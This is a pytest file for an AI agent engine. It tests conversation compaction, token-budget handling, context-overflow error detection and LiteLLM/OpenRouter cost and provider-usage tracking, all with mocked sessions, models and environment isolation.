"""AI Agent step 8: engine context, cost, end-to-end and model configuration.

Consolidated and re-verified against the current implementation.
Legacy sources:
- tests/test_57_engine_context_cost_e2e_models.py
"""

from __future__ import annotations

import os
import sys
from collections.abc import Iterator
from pathlib import Path

import pytest

pytest.importorskip("agents")

_SRC = Path(__file__).resolve().parents[1] / "src"
for _entry in (str(_SRC), str(_SRC / "riftavyr_evolution" / "python")):
    if _entry not in sys.path:
        sys.path.insert(0, _entry)

from security_analyzer.core import env_loader  # noqa: E402

_SCRUB_PREFIXES = ("RIFTAVYR_", "ACTION_APPROVAL_", "DEDUPE_LLM_", "SECURITY_ANALYZER_")
_SCRUB_SUFFIXES = ("_API_KEY", "_API_BASE")


@pytest.fixture(autouse=True)
def _hermetic_environment() -> Iterator[None]:
    """Scrub RIFTAVYR/provider variables and block fallback .env discovery for every test."""
    saved = dict(os.environ)
    original_fallback_env_files = env_loader._fallback_env_files
    env_loader._fallback_env_files = lambda: []
    for key in list(os.environ):
        if key.startswith(_SCRUB_PREFIXES) or key.endswith(_SCRUB_SUFFIXES):
            del os.environ[key]
    try:
        yield
    finally:
        os.environ.clear()
        os.environ.update(saved)
        env_loader._fallback_env_files = original_fallback_env_files



@pytest.fixture(autouse=True)
def _isolate_mcp_config(monkeypatch, tmp_path_factory, _hermetic_environment) -> None:
    """Keep tests from connecting to a developer's configured MCP servers."""
    missing = tmp_path_factory.mktemp("mcp-isolation") / "no-servers.json"
    monkeypatch.setenv("RIFTAVYR_AGENT_MCP_CONFIG", str(missing))
    monkeypatch.delenv("RIFTAVYR_AGENT_MCP_ONLY", raising=False)
    monkeypatch.delenv("RIFTAVYR_AGENT_MCP_EXCLUDE", raising=False)


@pytest.fixture(autouse=True)
def _plain_terminal(monkeypatch, _hermetic_environment) -> None:
    """Make rich terminal output deterministic in tests."""
    monkeypatch.setenv("TERM", "dumb")
    for name in ("COLORTERM", "FORCE_COLOR", "NO_COLOR", "TTY_COMPATIBLE"):
        monkeypatch.delenv(name, raising=False)


@pytest.fixture(autouse=True)
def _isolate_approval_history(monkeypatch, tmp_path_factory, _hermetic_environment) -> None:
    """Keep approval history out of the developer's home directory."""
    from security_analyzer.agent_engine.interface.tui import approval_history

    monkeypatch.setattr(approval_history, "HISTORY_DIR", tmp_path_factory.mktemp("approval-history"))


# ==========================================================================
# Source section 1/1: test_engine_context_cost_e2e_models.py
# ==========================================================================
# ============================================================================
# merged from test_context_compaction__cost_tracking.py
# ============================================================================
import pytest as _merge_pytest  # noqa: E402

# ============================================================================
# Merged from legacy tests/test_57_engine_context_cost_e2e_models.py
# ============================================================================
# ============================================================================
# merged from test_context_compaction.py
# ============================================================================
"""Combined tests from: test_compaction.py, test_context_budget.py."""

from types import SimpleNamespace  # noqa: E402
from typing import TYPE_CHECKING, Any  # noqa: E402

import pytest  # noqa: E402
from litellm.exceptions import BadRequestError, ContextWindowExceededError, RateLimitError  # noqa: E402
from openai.types.responses import ResponseOutputMessage, ResponseOutputText  # noqa: E402
from security_analyzer.agent_engine.config import ContextSettings, load_settings  # noqa: E402
from security_analyzer.agent_engine.llm import compaction, context_budget  # noqa: E402

if TYPE_CHECKING:
    from agents.memory.session_settings import SessionSettings


# ----------------------------------------------------------------------------
# Merged from test_compaction.py
# Tests for provider-agnostic conversation compaction.
# ----------------------------------------------------------------------------


class FakeSession:
    """Minimal in-memory Session for exercising compaction."""

    session_id = "fake"
    session_settings: SessionSettings | None = None

    def __init__(self, items: list[Any]) -> None:
        self._items = list(items)

    async def get_items(self, limit: int | None = None) -> list[Any]:
        return list(self._items) if limit is None else list(self._items[-limit:])

    async def add_items(self, items: list[Any]) -> None:
        self._items.extend(items)

    async def clear_session(self) -> None:
        self._items = []

    async def pop_item(self) -> Any:
        return self._items.pop() if self._items else None


def _user(text: str) -> dict[str, Any]:
    return {"role": "user", "content": text}


def _assistant(text: str) -> dict[str, Any]:
    return {"role": "assistant", "content": text}


def _call(call_id: str, name: str = "exec_command") -> dict[str, Any]:
    return {"type": "function_call", "call_id": call_id, "name": name, "arguments": "{}"}


def _output(call_id: str, text: str = "done") -> dict[str, Any]:
    return {"type": "function_call_output", "call_id": call_id, "output": text}


def _turns(n: int) -> list[dict[str, Any]]:
    items: list[dict[str, Any]] = []
    for i in range(n):
        items += [
            _user(f"task {i}"),
            _call(f"c{i}"),
            _output(f"c{i}", f"result {i}"),
            _assistant(f"ok {i}"),
        ]
    return items


def _has_orphan_tool_output(items: list[Any]) -> bool:
    call_ids = {i["call_id"] for i in items if compaction._is_tool_call(i)}
    return any(i["call_id"] not in call_ids for i in items if compaction._is_tool_output(i))


def test_is_context_overflow_uses_litellm_typed_error() -> None:
    overflow = ContextWindowExceededError(
        message="context length exceeded", model="m", llm_provider="openai"
    )
    assert compaction.is_context_overflow(overflow)
    assert not compaction.is_context_overflow(
        RateLimitError(message="slow down", model="m", llm_provider="openai")
    )
    assert not compaction.is_context_overflow(RuntimeError("maximum context length is 8192"))


def test_is_context_overflow_matches_untyped_openrouter_400() -> None:
    # OpenRouter overflows arrive as a plain BadRequestError, so match the message.
    openrouter = BadRequestError(
        message=(
            "litellm.BadRequestError: This endpoint's maximum context length is 16385 "
            "tokens. However, you requested about 75064 tokens. Please reduce the length "
            "of the messages."
        ),
        model="openrouter/openai/gpt-3.5-turbo",
        llm_provider="openrouter",
    )
    assert compaction.is_context_overflow(openrouter)


def test_is_context_overflow_ignores_rate_limit_shaped_bad_request() -> None:
    # A 400 that is really throttling must never be treated as an overflow.
    throttled = BadRequestError(
        message="Rate limit exceeded, please slow down",
        model="openrouter/openai/gpt-4o",
        llm_provider="openrouter",
    )
    assert not compaction.is_context_overflow(throttled)
    unrelated = BadRequestError(
        message="Invalid value for 'temperature'", model="m", llm_provider="openrouter"
    )
    assert not compaction.is_context_overflow(unrelated)


def test_select_split_never_orphans_tool_output(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(compaction, "count_tokens", lambda _m, t: len(t))
    items = _turns(10)
    split = compaction._select_split("m", items, keep_tokens=25)
    recent = items[split:]
    assert recent  # something is kept
    assert not _has_orphan_tool_output(recent)


def test_select_split_handles_parallel_calls(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(compaction, "count_tokens", lambda _m, _t: 1)
    # Two parallel calls then their two outputs.
    items = [
        _user("start"),
        _call("a"),
        _call("b"),
        _output("a"),
        _output("b"),
        _assistant("done"),
    ]
    # keep_tokens picks a boundary that would land between the calls/outputs.
    split = compaction._select_split("m", items, keep_tokens=2)
    assert not _has_orphan_tool_output(items[split:])


def _patch_budget(monkeypatch: pytest.MonkeyPatch, *, keep_tokens: int, window: int) -> None:
    monkeypatch.setattr(compaction, "count_tokens", lambda _m, t: len(t))
    monkeypatch.setattr(compaction, "context_window", lambda _m: window)
    monkeypatch.setattr(compaction, "output_limit", lambda _m: 0)
    context = ContextSettings()
    context.keep_tokens = keep_tokens
    context.compact_buffer_tokens = 0
    context.summary_max_tokens = 64
    context.auto_compact = True
    settings = SimpleNamespace(
        context=context,
        llm=SimpleNamespace(
            api_key=None, api_base=None, timeout=1, extra_headers=None, extra_body=None
        ),
    )
    monkeypatch.setattr(compaction, "load_settings", lambda: settings)


def _model_response(text: str) -> Any:
    chunk = ResponseOutputText(annotations=[], text=text, type="output_text")
    message = ResponseOutputMessage(
        id="msg", content=[chunk], role="assistant", status="completed", type="message"
    )
    return SimpleNamespace(output=[message])


def _patch_summary(
    monkeypatch: pytest.MonkeyPatch, text: str, captured: dict[str, Any] | None = None
) -> None:
    class FakeModel:
        async def get_response(self, **kwargs: Any) -> Any:
            if captured is not None:
                captured.update(kwargs)
            return _model_response(text)

    class FakeProvider:
        def get_model(self, model_name: str | None) -> Any:
            if captured is not None:
                captured["model"] = model_name
            return FakeModel()

    monkeypatch.setattr(compaction, "RiftavyrAgentProvider", FakeProvider)


@pytest.mark.asyncio
async def test_maybe_compact_noop_when_within_budget(monkeypatch: pytest.MonkeyPatch) -> None:
    _patch_budget(monkeypatch, keep_tokens=50, window=1_000_000)
    session = FakeSession(_turns(10))
    before = await session.get_items()

    assert await compaction.maybe_compact(session, model="m") is False
    assert await session.get_items() == before


@pytest.mark.asyncio
async def test_maybe_compact_rewrites_and_keeps_pairs(monkeypatch: pytest.MonkeyPatch) -> None:
    _patch_budget(monkeypatch, keep_tokens=30, window=4_000)
    _patch_summary(monkeypatch, "SUMMARY BODY")
    session = FakeSession(_turns(12))

    assert await compaction.maybe_compact(session, model="m", force=True) is True

    items = await session.get_items()
    assert items[0]["role"] == "user"
    assert items[0]["content"].startswith(compaction._CHECKPOINT_TAG)
    assert "SUMMARY BODY" in items[0]["content"]
    assert len(items) < len(_turns(12))
    assert not _has_orphan_tool_output(items)


@pytest.mark.asyncio
async def test_maybe_compact_updates_previous_summary(monkeypatch: pytest.MonkeyPatch) -> None:
    # Window large enough to leave real room for the summary instructions.
    _patch_budget(monkeypatch, keep_tokens=30, window=4_000)
    captured: dict[str, Any] = {}
    _patch_summary(monkeypatch, "NEW", captured)

    prior = compaction._checkpoint_item("OLD SUMMARY TEXT")
    session = FakeSession([prior, *_turns(12)])

    assert await compaction.maybe_compact(session, model="m", force=True) is True
    assert "OLD SUMMARY TEXT" in captured["input"]


@pytest.mark.asyncio
async def test_summarize_routes_through_provider_with_settings(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _patch_budget(monkeypatch, keep_tokens=30, window=4_000)
    monkeypatch.setattr(
        compaction,
        "load_settings",
        lambda: SimpleNamespace(
            llm=SimpleNamespace(
                api_key=None,
                api_base=None,
                timeout=1,
                extra_headers={"X-Feature-Key": "svc"},
                extra_body={"service_tier": "flex"},
            )
        ),
    )
    captured: dict[str, Any] = {}
    _patch_summary(monkeypatch, "S", captured)

    assert await compaction._summarize("litellm/openai/some-model", "p", 64) == "S"
    assert captured["model"] == "litellm/openai/some-model"
    settings = captured["model_settings"]
    assert settings.extra_headers == {"X-Feature-Key": "svc"}
    assert settings.extra_body == {"service_tier": "flex"}
    assert settings.max_tokens == 64


def test_fit_to_tokens_truncates_oversized_text(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(compaction, "count_tokens", lambda _m, t: len(t))
    text = "x" * 10_000

    fitted = compaction._fit_to_tokens("m", text, 500)

    assert len(fitted) <= 500
    assert compaction._HEAD_TRUNCATED_MARKER in fitted
    # Small text is returned untouched.
    assert compaction._fit_to_tokens("m", "short", 500) == "short"


def test_summary_output_tokens_capped_at_model_limit(monkeypatch: pytest.MonkeyPatch) -> None:
    context = ContextSettings()
    monkeypatch.setattr(compaction, "load_settings", lambda: SimpleNamespace(context=context))

    monkeypatch.setattr(compaction, "output_limit", lambda _m: 1_000)
    context.summary_max_tokens = 4_096
    # Configured allowance above the model cap is clamped down to the cap.
    assert compaction._summary_output_tokens("m") == 1_000
    # Below the cap, the configured value is used unchanged.
    context.summary_max_tokens = 500
    assert compaction._summary_output_tokens("m") == 500


@pytest.mark.asyncio
async def test_maybe_compact_bounds_summary_prompt(monkeypatch: pytest.MonkeyPatch) -> None:
    # A tiny window with a huge head must not send an oversized summary request.
    _patch_budget(monkeypatch, keep_tokens=30, window=4_000)
    captured: dict[str, Any] = {}
    _patch_summary(monkeypatch, "S", captured)
    big_turns = [{"role": "user", "content": "y" * 2_000} for _ in range(50)]
    session = FakeSession(big_turns)

    assert await compaction.maybe_compact(session, model="m") is True
    # count_tokens==len(chars); prompt must fit the model window.
    assert len(captured["input"]) <= 4_000


@pytest.mark.asyncio
async def test_summary_request_fits_when_room_is_below_old_floor(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    # Head-input budget must shrink to the real room so the request fits.
    instructions = len(compaction._SUMMARY_INSTRUCTIONS)
    window = instructions + 64 + 256 + 300  # summary_max(64)+slack(256)+room(300)
    _patch_budget(monkeypatch, keep_tokens=30, window=window)
    captured: dict[str, Any] = {}
    _patch_summary(monkeypatch, "S", captured)
    session = FakeSession([{"role": "user", "content": "y" * 5_000} for _ in range(20)])

    assert await compaction.maybe_compact(session, model="m") is True
    assert len(captured["input"]) <= window


@pytest.mark.asyncio
async def test_maybe_compact_skips_when_summary_fails(monkeypatch: pytest.MonkeyPatch) -> None:
    _patch_budget(monkeypatch, keep_tokens=30, window=4_000)

    class BoomModel:
        async def get_response(self, **_kwargs: Any) -> Any:
            raise RuntimeError("boom")

    class BoomProvider:
        def get_model(self, _model_name: str | None) -> Any:
            return BoomModel()

    monkeypatch.setattr(compaction, "RiftavyrAgentProvider", BoomProvider)
    session = FakeSession(_turns(12))
    before = await session.get_items()

    assert await compaction.maybe_compact(session, model="m", force=True) is False
    assert await session.get_items() == before


@pytest.mark.asyncio
async def test_maybe_compact_skips_when_no_room_to_summarise(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    # No room for any head -> no (doomed) summary is attempted.
    _patch_budget(monkeypatch, keep_tokens=30, window=200)
    captured: dict[str, Any] = {}
    _patch_summary(monkeypatch, "S", captured)
    session = FakeSession(_turns(12))
    before = await session.get_items()

    assert await compaction.maybe_compact(session, model="m", force=True) is False
    assert not captured
    assert await session.get_items() == before


# ----------------------------------------------------------------------------
# Merged from test_context_budget.py
# Tests for model-aware token budgets.
# ----------------------------------------------------------------------------


def test_context_window_known_model() -> None:
    # gpt-4o is mapped by LiteLLM at 128k input tokens.
    assert context_budget.context_window("gpt-4o") == 128_000


def test_context_window_strips_provider_prefix() -> None:
    assert context_budget.context_window("openai/gpt-4o") == 128_000


def test_context_window_chatgpt_prefix_skips_provider_auth(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    context_budget._model_info.cache_clear()
    calls: list[str] = []

    def _model_info(model: str) -> dict[str, int]:
        calls.append(model)
        return {"max_input_tokens": 1_050_000, "max_output_tokens": 128_000}

    monkeypatch.setattr("litellm.get_model_info", _model_info)
    try:
        assert context_budget.context_window("chatgpt/gpt-5.6-luna") == 1_050_000
        assert calls == ["gpt-5.6-luna"]
    finally:
        context_budget._model_info.cache_clear()


def test_context_window_unmapped_uses_fallback(monkeypatch: pytest.MonkeyPatch) -> None:
    context_budget._model_info.cache_clear()

    def _raise(_model: str) -> dict[str, int]:
        raise ValueError("This model isn't mapped yet.")

    monkeypatch.setattr("litellm.get_model_info", _raise)
    expected = load_settings().context.fallback_context_tokens
    assert context_budget.context_window("totally-made-up-model") == expected
    context_budget._model_info.cache_clear()


def test_count_tokens_fallback_on_error(monkeypatch: pytest.MonkeyPatch) -> None:
    def _raise(**_kwargs: object) -> int:
        raise RuntimeError("no tokenizer")

    monkeypatch.setattr("litellm.token_counter", _raise)
    # Falls back to UTF-8 byte length (upper bound on tokens).
    assert context_budget.count_tokens("weird-model", "x" * 400) == 400
    assert context_budget.count_tokens("weird-model", "😀" * 10) == 40


def test_count_tokens_empty_is_zero() -> None:
    assert context_budget.count_tokens("gpt-4o", "") == 0


# ============================================================================
# merged from test_cost_tracking.py
# ============================================================================
"""Tests for provider-reported LLM cost capture."""


import json  # noqa: E402
import uuid  # noqa: E402
from datetime import UTC, datetime, timedelta  # noqa: E402
from unittest.mock import MagicMock, call, patch  # noqa: E402

import httpx  # noqa: E402
import litellm  # noqa: E402
from litellm.types.utils import LlmProviders  # noqa: E402
from litellm.utils import ProviderConfigManager  # noqa: E402
from security_analyzer.agent_engine.config.models import (  # noqa: E402
    _configure_litellm_compatibility,
    _install_openrouter_stream_cost_capture,
)
from security_analyzer.agent_engine.core.hooks import ReportUsageHooks  # noqa: E402
from security_analyzer.agent_engine.llm import request_log  # noqa: E402
from security_analyzer.agent_engine.report.usage import LLMUsageLedger  # noqa: E402

from security_analyzer.agent_engine.report.state import (  # noqa: E402
    ReportState,
    litellm_cost_callback,
    openrouter_stream_cost,
    record_llm_request,
    set_global_report_state,
    streamed_openrouter_costs,
)

if TYPE_CHECKING:
    from litellm.types.llms.openai import AllMessageValues


@pytest.fixture(autouse=False)
def _clear_streamed_costs() -> None:
    streamed_openrouter_costs.clear()


@_merge_pytest.mark.usefixtures('_clear_streamed_costs')
def test_streaming_logging_stays_enabled_for_cost_callback() -> None:
    with (
        patch.object(litellm, "disable_streaming_logging", new=True),
        patch("security_analyzer.agent_engine.config.models._register_litellm_cost_callback") as register,
    ):
        _configure_litellm_compatibility()
        assert litellm.disable_streaming_logging is False
        register.assert_called_once_with()


@_merge_pytest.mark.usefixtures('_clear_streamed_costs')
def test_cost_callback_reads_openrouter_stream_usage_cost() -> None:
    report_state = MagicMock()
    response = SimpleNamespace(
        usage=SimpleNamespace(cost=1.2345),
        _hidden_params={},
    )

    with patch("security_analyzer.agent_engine.report.state.get_global_report_state", return_value=report_state):
        litellm_cost_callback({"response_cost": None}, response)

    report_state.record_observed_llm_cost.assert_called_once_with(1.2345)


@_merge_pytest.mark.usefixtures('_clear_streamed_costs')
def test_cost_callback_reads_usage_cost_from_mapping_response() -> None:
    report_state = MagicMock()
    response = {"usage": {"cost": 0.125}}

    with patch("security_analyzer.agent_engine.report.state.get_global_report_state", return_value=report_state):
        litellm_cost_callback({}, response)

    report_state.record_observed_llm_cost.assert_called_once_with(0.125)


@_merge_pytest.mark.usefixtures('_clear_streamed_costs')
def test_cost_callback_reads_byok_upstream_inference_cost() -> None:
    report_state = MagicMock()
    response = SimpleNamespace(
        usage=SimpleNamespace(
            cost=0,
            is_byok=True,
            cost_details=SimpleNamespace(upstream_inference_cost=6.75e-06),
        ),
        _hidden_params={},
    )

    with patch("security_analyzer.agent_engine.report.state.get_global_report_state", return_value=report_state):
        litellm_cost_callback({"response_cost": None}, response)

    report_state.record_observed_llm_cost.assert_called_once_with(6.75e-06)


@_merge_pytest.mark.usefixtures('_clear_streamed_costs')
def test_cost_callback_sums_usage_cost_and_upstream_inference_cost() -> None:
    report_state = MagicMock()
    response = {
        "usage": {
            "cost": 0.01,
            "is_byok": True,
            "cost_details": {"upstream_inference_cost": 0.2},
        }
    }

    with patch("security_analyzer.agent_engine.report.state.get_global_report_state", return_value=report_state):
        litellm_cost_callback({}, response)

    report_state.record_observed_llm_cost.assert_called_once_with(pytest.approx(0.21))


@_merge_pytest.mark.usefixtures('_clear_streamed_costs')
def test_cost_callback_ignores_upstream_cost_for_non_byok_responses() -> None:
    report_state = MagicMock()
    response = {
        "usage": {
            "cost": 0.05,
            "is_byok": False,
            "cost_details": {"upstream_inference_cost": 0.04},
        }
    }

    with patch("security_analyzer.agent_engine.report.state.get_global_report_state", return_value=report_state):
        litellm_cost_callback({}, response)

    report_state.record_observed_llm_cost.assert_called_once_with(0.05)


@_merge_pytest.mark.usefixtures('_clear_streamed_costs')
def test_cost_callback_estimates_cost_with_provider_prefixed_model() -> None:
    report_state = MagicMock()
    response = {"usage": {"prompt_tokens": 10, "completion_tokens": 5, "total_tokens": 15}}
    kwargs = {
        "response_cost": None,
        "model": "anthropic/claude-sonnet-4.5",
        "litellm_params": {"custom_llm_provider": "openrouter"},
    }

    def fake_completion_cost(**kwargs: object) -> float:
        if kwargs["model"] == "openrouter/anthropic/claude-sonnet-4.5":
            return 0.5
        raise ValueError(kwargs["model"])

    with (
        patch("security_analyzer.agent_engine.report.state.get_global_report_state", return_value=report_state),
        patch("security_analyzer.agent_engine.report.state.resolve_litellm_model", side_effect=lambda model: model),
        patch("litellm.completion_cost", side_effect=fake_completion_cost),
    ):
        litellm_cost_callback(kwargs, response)

    report_state.record_observed_llm_cost.assert_called_once_with(0.5)


@_merge_pytest.mark.usefixtures('_clear_streamed_costs')
def test_cost_callback_estimates_cost_with_bare_model_fallback() -> None:
    report_state = MagicMock()
    response = {"usage": {"prompt_tokens": 10, "completion_tokens": 5, "total_tokens": 15}}
    kwargs = {
        "response_cost": None,
        "model": "openai/gpt-4o-mini",
        "litellm_params": {"custom_llm_provider": "openrouter"},
    }

    def fake_completion_cost(**kwargs: object) -> float:
        if kwargs["model"] == "openai/gpt-4o-mini":
            return 0.025
        raise ValueError(kwargs["model"])

    with (
        patch("security_analyzer.agent_engine.report.state.get_global_report_state", return_value=report_state),
        patch("litellm.completion_cost", side_effect=fake_completion_cost),
    ):
        litellm_cost_callback(kwargs, response)

    report_state.record_observed_llm_cost.assert_called_once_with(0.025)


@_merge_pytest.mark.usefixtures('_clear_streamed_costs')
def test_cost_callback_records_nothing_when_no_cost_available() -> None:
    report_state = MagicMock()
    response = {"usage": {"prompt_tokens": 10, "completion_tokens": 5, "total_tokens": 15}}

    with (
        patch("security_analyzer.agent_engine.report.state.get_global_report_state", return_value=report_state),
        patch("litellm.completion_cost", side_effect=ValueError("unknown model")),
    ):
        litellm_cost_callback({"response_cost": None, "model": "x/y"}, response)

    report_state.record_observed_llm_cost.assert_not_called()


@_merge_pytest.mark.usefixtures('_clear_streamed_costs')
def test_openrouter_stream_cost_extracts_plain_and_byok_totals() -> None:
    assert openrouter_stream_cost({"cost": 0.003168}) == pytest.approx(0.003168)
    assert openrouter_stream_cost(
        {"cost": 0.01, "is_byok": True, "cost_details": {"upstream_inference_cost": 0.2}}
    ) == pytest.approx(0.21)
    # Upstream cost is only added for BYOK responses.
    assert openrouter_stream_cost(
        {"cost": 0.05, "is_byok": False, "cost_details": {"upstream_inference_cost": 0.04}}
    ) == pytest.approx(0.05)
    assert openrouter_stream_cost({"prompt_tokens": 10}) is None
    assert openrouter_stream_cost(None) is None


@_merge_pytest.mark.usefixtures('_clear_streamed_costs')
def test_cost_callback_recovers_streamed_openrouter_cost_by_response_id() -> None:
    report_state = MagicMock()
    streamed_openrouter_costs.remember("gen-abc", {"cost": 0.42})
    # LiteLLM strips cost from the rebuilt streamed usage; only the id survives.
    response = SimpleNamespace(id="gen-abc", usage=SimpleNamespace(cost=None), _hidden_params={})

    with (
        patch("security_analyzer.agent_engine.report.state.get_global_report_state", return_value=report_state),
        patch("litellm.completion_cost", side_effect=ValueError("unknown model")),
    ):
        litellm_cost_callback({"response_cost": None, "model": "moonshotai/kimi-k3"}, response)

    report_state.record_observed_llm_cost.assert_called_once_with(0.42)
    # The entry is consumed so a later response cannot double-count it.
    assert streamed_openrouter_costs.take(response) is None


@_merge_pytest.mark.usefixtures('_clear_streamed_costs')
def test_streamed_openrouter_cost_prefers_provider_report_over_estimate() -> None:
    report_state = MagicMock()
    streamed_openrouter_costs.remember("gen-xyz", {"cost": 0.9})
    response = SimpleNamespace(
        id="gen-xyz",
        usage=SimpleNamespace(prompt_tokens=10, completion_tokens=5, total_tokens=15),
        _hidden_params={},
    )

    with (
        patch("security_analyzer.agent_engine.report.state.get_global_report_state", return_value=report_state),
        patch("litellm.completion_cost", return_value=0.1) as estimate,
    ):
        litellm_cost_callback({"response_cost": None, "model": "moonshotai/kimi-k3"}, response)

    report_state.record_observed_llm_cost.assert_called_once_with(0.9)
    estimate.assert_not_called()


@_merge_pytest.mark.usefixtures('_clear_streamed_costs')
def test_streamed_openrouter_costs_ignores_entries_without_cost() -> None:
    streamed_openrouter_costs.remember("gen-none", {"prompt_tokens": 10})
    streamed_openrouter_costs.remember("", {"cost": 0.5})
    assert streamed_openrouter_costs.take(SimpleNamespace(id="gen-none")) is None


@_merge_pytest.mark.usefixtures('_clear_streamed_costs')
def test_streamed_openrouter_costs_cleared_on_new_run() -> None:
    streamed_openrouter_costs.remember("gen-stale", {"cost": 0.7})
    try:
        set_global_report_state(ReportState.__new__(ReportState))
        assert streamed_openrouter_costs.take(SimpleNamespace(id="gen-stale")) is None
    finally:
        set_global_report_state(None)


@_merge_pytest.mark.usefixtures('_clear_streamed_costs')
def test_openrouter_stream_handler_records_cost() -> None:
    _install_openrouter_stream_cost_capture()
    # Resolve the config the way LiteLLM does in production so we prove the
    # override is actually reachable through provider resolution, not just as a
    # directly-constructed class.
    config = ProviderConfigManager.get_provider_chat_config(
        model="moonshotai/kimi-k3", provider=LlmProviders.OPENROUTER
    )
    assert config is not None
    assert type(config).__name__ == "_RiftavyrAgentOpenrouterConfig"
    handler = config.get_model_response_iterator(streaming_response=iter([]), sync_stream=True)

    chunk = {
        "id": "gen-stream",
        "created": 1,
        "model": "moonshotai/kimi-k3",
        "choices": [{"index": 0, "delta": {"content": None}}],
        "usage": {"prompt_tokens": 89, "completion_tokens": 138, "cost": 0.0035055},
    }
    handler.chunk_parser(chunk)

    assert streamed_openrouter_costs.take(SimpleNamespace(id="gen-stream")) == pytest.approx(
        0.0035055
    )


@_merge_pytest.mark.usefixtures('_clear_streamed_costs')
def test_openrouter_tallies_provider() -> None:
    _install_openrouter_stream_cost_capture()
    config = ProviderConfigManager.get_provider_chat_config(
        model="z-ai/glm-5.3", provider=LlmProviders.OPENROUTER
    )
    assert config is not None
    handler = config.get_model_response_iterator(streaming_response=iter([]), sync_stream=True)
    report_state = MagicMock()
    usage = {
        "prompt_tokens": 1000,
        "completion_tokens": 10,
        "cost": 0.002,
        "prompt_tokens_details": {"cached_tokens": 900},
    }
    with patch("security_analyzer.agent_engine.report.state.get_global_report_state", return_value=report_state):
        handler.chunk_parser(
            {
                "id": "gen-a",
                "created": 1,
                "model": "z-ai/glm-5.3",
                "provider": "Together",
                "choices": [{"index": 0, "delta": {"content": None}}],
                "usage": usage,
            }
        )
        # Non-streamed replies (LLM_DISABLE_STREAMING) carry the same fields.
        reply = {
            "choices": [{"message": {"role": "assistant"}}],
            "provider": "Together",
            "usage": usage,
        }
        config.transform_response(
            "z-ai/glm-5.3",
            httpx.Response(200, json=reply),
            litellm.ModelResponse(),
            MagicMock(),
            {},
            [],
            {},
            {},
            None,
        )

    tally = call("Together", agent_id=None, input_tokens=1000, cached_tokens=900, cost=0.002)
    assert report_state.record_llm_provider.call_args_list == [tally, tally]


@_merge_pytest.mark.usefixtures('_clear_streamed_costs')
def test_provider_tally_survives_run_record_round_trip() -> None:
    ledger = LLMUsageLedger()
    for input_tokens, cached_tokens, cost in [(1000, 900, 0.002), (500, 0, 0.001)]:
        ledger.record_provider(
            "Together",
            agent_id=None,
            input_tokens=input_tokens,
            cached_tokens=cached_tokens,
            cost=cost,
            cache_block_tokens=128,
        )

    restored = LLMUsageLedger()
    restored.hydrate(ledger.to_record())

    assert restored.to_record()["providers"] == {
        "Together": {
            "requests": 2,
            "input_tokens": 1500,
            "cached_tokens": 900,
            "cost": 0.003,
            "cache_misses": 0,
            "missed_tokens": 0,
        }
    }


@_merge_pytest.mark.usefixtures('_clear_streamed_costs')
def test_provider_tally_counts_cache_misses_per_agent() -> None:
    ledger = LLMUsageLedger()
    calls = [
        ("Z.AI", "a1", 1000, 0),  # first call: nothing to miss
        ("Z.AI", "a1", 1200, 960),  # 40 short of the previous 1000: within a block
        ("DeepInfra", "a1", 1500, 200),  # 1000 of the previous 1200 lost
        ("Z.AI", "a2", 800, 0),  # another agent's first call
        ("Z.AI", "a1", 600, 0),  # prompt shrank: compaction, not a miss
    ]
    for provider, agent_id, input_tokens, cached_tokens in calls:
        ledger.record_provider(
            provider,
            agent_id=agent_id,
            input_tokens=input_tokens,
            cached_tokens=cached_tokens,
            cost=0.0,
            cache_block_tokens=128,
        )

    providers = ledger.to_record()["providers"]
    assert providers["DeepInfra"]["cache_misses"] == 1
    assert providers["DeepInfra"]["missed_tokens"] == 1000
    assert providers["Z.AI"]["cache_misses"] == 0


@_merge_pytest.mark.usefixtures('_clear_streamed_costs')
def test_openrouter_request_carries_agent_session_id() -> None:
    _install_openrouter_stream_cost_capture()
    config = ProviderConfigManager.get_provider_chat_config(
        model="moonshotai/kimi-k3", provider=LlmProviders.OPENROUTER
    )
    assert config is not None
    messages: list[AllMessageValues] = [{"role": "user", "content": "hi"}]

    def body() -> dict[str, Any]:
        return config.transform_request("moonshotai/kimi-k3", messages, {}, {}, {})

    assert "session_id" not in body()
    token = request_log.bind_call_context("a1b2c3d4", "root")
    try:
        assert "session_id" not in body()
        with patch("security_analyzer.agent_engine.config.models.load_settings") as settings:
            settings.return_value.llm.openrouter_sticky_sessions = True
            session_id = body()["session_id"]
            assert str(uuid.UUID(session_id)) == session_id
            assert body()["session_id"] == session_id
    finally:
        request_log.reset_call_context(token)


def _openrouter_config() -> Any:
    _install_openrouter_stream_cost_capture()
    config = ProviderConfigManager.get_provider_chat_config(
        model="z-ai/glm-5.3", provider=LlmProviders.OPENROUTER
    )
    assert config is not None
    return config


@_merge_pytest.mark.usefixtures('_clear_streamed_costs')
def test_openrouter_records_upstream_of_stream_and_mid_stream_error() -> None:
    handler = _openrouter_config().get_model_response_iterator(
        streaming_response=iter([]), sync_stream=True
    )
    reply = request_log.HttpReply()
    token = request_log._http_reply.set(reply)
    try:
        handler.chunk_parser(
            {
                "id": "gen-a",
                "created": 1,
                "model": "z-ai/glm-5.3",
                "provider": "Relace",
                "choices": [{"index": 0, "delta": {"content": "x"}}],
            }
        )
        assert reply.upstream_provider == "Relace"
        assert reply.upstream_error_type is None
        with pytest.raises(Exception, match="incomplete tool call"):
            handler.chunk_parser(
                {
                    "id": "gen-a",
                    "provider": "Relace",
                    "error": {
                        "code": 400,
                        "message": "Generation stopped with an incomplete tool call.",
                        "metadata": {"error_type": "invalid_request"},
                    },
                }
            )
    finally:
        request_log._http_reply.reset(token)
    assert reply.upstream_provider == "Relace"
    assert reply.upstream_error_type == "invalid_request"


@_merge_pytest.mark.usefixtures('_clear_streamed_costs')
def test_openrouter_records_upstream_of_pre_stream_error() -> None:
    body = {
        "error": {
            "message": "Provider returned error",
            "code": 400,
            "metadata": {"raw": "...", "provider_name": "InferenceNet"},
        }
    }
    reply = request_log.HttpReply()
    token = request_log._http_reply.set(reply)
    try:
        _openrouter_config().get_error_class(json.dumps(body), 400, {})
        _openrouter_config().get_error_class("<html>502 Bad Gateway</html>", 502, {})
    finally:
        request_log._http_reply.reset(token)
    assert reply.upstream_provider == "InferenceNet"
    assert reply.upstream_error_type is None


